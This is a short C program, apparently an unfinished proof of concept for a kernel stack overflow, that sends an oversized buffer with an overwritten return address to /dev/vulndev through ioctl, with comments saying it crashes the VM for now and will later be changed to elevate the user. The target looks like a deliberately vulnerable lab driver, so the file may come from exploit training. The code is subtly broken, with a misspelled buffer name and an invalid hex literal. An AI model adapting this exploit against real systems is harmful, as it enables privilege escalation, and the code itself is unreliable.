#include <stdio.h>
#include <fcntl.h>
#include <string.h>
#include <sys/ioctl.h>

struct v_req {unsigned long len; void *buf;};
#define VULN_OVERFLOW _IOW('V', 1, struct v_req)

#define OFFSET 128 /*bytes from buffer to start return addr*/

int main(void){
    unsigned char paylaod[OFFSET + 8];
    memset(payload, 'A', OFFSET); /*fill with 'A' */
    *(unsigned long *)(payload + OFFSET) = 0xreplaced; /*replace retrun addr*/

    int fd = open("/dev/vulndev", O_RDWR);
    struct v_req req = {sizeof(payload), payload}; /*will change this to elevate user*/
    ioctl(fd, VULN_OVERFLOW, &req); /*right now will crash*/

    printf("sent overflow, VM should crash");
    return 0;
}